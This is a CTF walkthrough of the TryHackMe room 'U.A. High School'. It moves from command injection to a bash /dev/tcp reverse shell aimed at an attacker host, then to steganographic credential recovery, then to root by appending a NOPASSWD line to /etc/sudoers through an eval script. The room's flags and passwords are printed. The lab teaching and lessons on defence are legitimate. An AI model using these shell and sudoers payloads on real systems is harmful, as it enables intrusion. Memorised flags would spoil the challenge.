---
tags:
  - CTF
  - TryHackMe
  - writeup
  - command-injection
  - steganography
  - steghide
  - magic-bytes
  - eval
  - arbitrary-file-write
  - sudo
  - linux-privesc
  - web
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  user: "THM{W3lC0m3_D3kU_1A_0n3f0rAll??}"
  root: "THM{Y0U_4r3_7h3_NUm83r_1_H3r0}"
---

# U.A. High School — TryHackMe

---

## Summary

My Hero Academia themed Linux box. A hidden PHP page on port 80 is vulnerable to OS command injection via a parameter, providing a www-data shell. Enumeration reveals a base64-encoded passphrase in `/var/www/Hidden_Content/` and a corrupted JPEG image (`oneforall.jpg`) in the assets directory with mismatched magic bytes (PNG headers on a .jpg file). Fixing the magic bytes and using steghide with the passphrase extracts SSH credentials for user `deku`. Privilege escalation exploits a sudo-permitted feedback script that uses `eval "echo $feedback"` with an incomplete character blacklist, allowing arbitrary file writes as root. Writing a sudoers entry grants full root access.

---

## Flags

| Question | Answer |
|----------|--------|
| User flag | `THM{W3lC0m3_D3kU_1A_0n3f0rAll??}` |
| Root flag | `THM{Y0U_4r3_7h3_NUm83r_1_H3r0}` |

---

## Enumeration

```bash
echo "<TARGET_IP> uahschool.com" | sudo tee -a /etc/hosts
nmap -sC -sV <TARGET_IP>
```

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41
```

### Web Recon

The site is a U.A. High School themed page. Contact form exists but is non-functional.

```bash
ffuf -u http://<TARGET_IP>/FUZZ -w /usr/share/seclists/Discovery/Web-Content/big.txt -e .php
```

Discovers a hidden PHP file (e.g., `index.php` or similar) and `assets/images/` directory.

---

## Step 1 — Command Injection via Hidden PHP Page

Fuzzing the discovered PHP page for parameters reveals one that accepts input and passes it to a system command:

```bash
ffuf -u "http://<TARGET_IP>/page.php?FUZZ=id" -w /usr/share/seclists/Discovery/Web-Content/common.txt -fs <default_size>
```

Testing confirms OS command injection. Establish a reverse shell:

```bash
# Listener
nc -lnvp 4444

# Via the vulnerable parameter (URL-encode as needed)
curl "http://<TARGET_IP>/page.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/<ATTACKER_IP>/4444+0>%261'"
```

```
www-data@myheroacademia:~$ id
uid=33(www-data) gid=33(www-data)
```

---

## Step 2 — Passphrase and Corrupted Image Discovery

### Hidden Content

```bash
cat /var/www/Hidden_Content/passphrase.txt | base64 -d
# AllmightForEver!!!
```

### Corrupted Image

Download `oneforall.jpg` from `/assets/images/`:

```bash
wget http://<TARGET_IP>/assets/images/oneforall.jpg
file oneforall.jpg
# oneforall.jpg: PNG image data (but extension is .jpg!)
```

The file has **PNG magic bytes** but a `.jpg` extension. Steghide requires valid JPEG format.

### Fixing Magic Bytes

Use `hexeditor` to replace the first bytes from PNG signature to JPEG:

**PNG magic:** `89 50 4E 47 0D 0A 1A 0A`
**JPEG magic:** `FF D8 FF E0`

Replace the PNG header with JPEG magic bytes and save.

```bash
file oneforall.jpg
# oneforall.jpg: JPEG image data
```

> [!tip] **Magic Bytes Fix Tools**
> Use `hexeditor`, `hexedit`, or a tool like [MagicBytes](https://github.com/Haxrein/MagicBytes) to repair corrupted file headers. The `file` command reads magic bytes, not extensions, to determine file type.

---

## Step 3 — Steghide Extraction → SSH as deku (User Flag)

```bash
steghide extract -sf oneforall.jpg -p 'AllmightForEver!!!'
# wrote extracted data to "creds.txt"

cat creds.txt
# Hi Deku, this is the only way I've found to give you your account
# credentials, as soon as you have them, delete this file:
# deku:One?For?All_!!one1/A
```

### SSH as deku

```bash
ssh deku@<TARGET_IP>
# Password: One?For?All_!!one1/A
```

```bash
cat ~/user.txt
# THM{W3lC0m3_D3kU_1A_0n3f0rAll??}
```

---

## Step 4 — eval Arbitrary File Write → Root (Root Flag)

### Sudo Permissions

```bash
sudo -l
# (ALL) /opt/NewComponent/feedback.sh
```

### Script Analysis

```bash
cat /opt/NewComponent/feedback.sh
```

The script:
1. Prompts for user feedback
2. Checks for blacklisted characters: `` ` ``, `)`, `$(`, `|`, `&`, `;`, `?`, `!`, `\`
3. If input passes the filter: `eval "echo $feedback"` and logs to `/var/log/feedback.txt`

Critical observation: **`>` and `/` are NOT blacklisted**, enabling output redirection to arbitrary files.

The file also has the immutable attribute (`i` flag via `chattr`), preventing modification even by the owner.

### Exploitation: Write to /etc/sudoers

```bash
sudo /opt/NewComponent/feedback.sh
# Enter your feedback:
deku ALL=NOPASSWD: ALL >> /etc/sudoers
# Feedback successfully saved.
```

The `eval "echo deku ALL=NOPASSWD: ALL >> /etc/sudoers"` executes as root, appending a passwordless sudo entry for deku.

```bash
sudo su
```

```
root@myheroacademia:~# cat /root/root.txt
# THM{Y0U_4r3_7h3_NUm83r_1_H3r0}
```

> [!warning] **Incomplete Character Blacklists are Bypassable**
> The script blocks many dangerous characters but misses `>` (redirection) and `/` (path separator). A blacklist must cover ALL dangerous characters or it fails entirely. Allowlists (only permitting alphanumeric + spaces) are the safer approach.

---

## Attack Chain Summary

```
Port 80 → hidden PHP page → parameter fuzzing → command injection
  → www-data shell → /var/www/Hidden_Content/passphrase.txt → base64 decode
  → /assets/images/oneforall.jpg (corrupted magic bytes: PNG → fix to JPEG)
  → steghide extract with passphrase → creds.txt → deku SSH password
  → SSH as deku → user flag
  → sudo feedback.sh → eval with incomplete blacklist
  → "deku ALL=NOPASSWD: ALL >> /etc/sudoers" → sudo su → root flag
```

---

## Key Concepts

**Magic Bytes vs File Extensions**

Operating systems and tools use magic bytes (the first few bytes of a file) to identify file type, not the file extension. When magic bytes don't match the extension, tools like `steghide` fail because they expect a valid JPEG structure. Fixing the header bytes to match the intended format restores functionality. Common magic bytes: JPEG (`FF D8 FF E0`), PNG (`89 50 4E 47`), PDF (`25 50 44 46`), ELF (`7F 45 4C 46`).

**eval with User Input = Arbitrary Code Execution**

Bash's `eval` command interprets its arguments as a shell command and executes the result. When user input reaches `eval` without complete sanitization, the attacker controls what the shell executes. In this room, `eval "echo $feedback"` with output redirection (`>>`) allows writing arbitrary content to any file as root. The fix is to never use `eval` with user input, or at minimum use an allowlist (not blacklist) for input validation.

**Steganography with Passphrases**

Steghide embeds and extracts data from JPEG and BMP files using a passphrase for encryption. The passphrase must be known or brute-forced (using `stegseek` with rockyou). In this room, the passphrase was found in a separate hidden file on the server, demonstrating why steganography challenges require thorough filesystem enumeration before attempting extraction.

---

## Lessons Learned

1. **When `file` reports a different type than the extension, fix the magic bytes.** A `.jpg` file with PNG magic bytes needs its header corrected before tools like steghide can process it. Keep a reference of common magic bytes handy.

2. **Blacklists for dangerous characters are inherently incomplete.** The feedback script blocked many shell metacharacters but missed `>` and `/`. One missing character is all it takes. Always prefer allowlists that only permit expected characters (alphanumeric, spaces).

3. **Base64-encoded files on web servers are worth decoding.** Hidden directories with encoded content (`passphrase.txt`) are common in CTFs. Always check `/var/www/` subdirectories after getting a shell as www-data.

4. **Arbitrary file write as root is equivalent to root access.** Writing to `/etc/sudoers`, `/etc/passwd`, `/root/.ssh/authorized_keys`, or any cron directory gives you full root control through different mechanisms.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `ffuf` / `gobuster` | Directory and parameter fuzzing |
| `nc` | Reverse shell listener |
| `hexeditor` | Magic bytes repair on corrupted JPEG |
| `steghide` | JPEG steganography extraction |
| `base64` | Passphrase decoding |
| `ssh` | Stable shell as deku |

---

*TryHackMe — U.A. High School | Pwned*
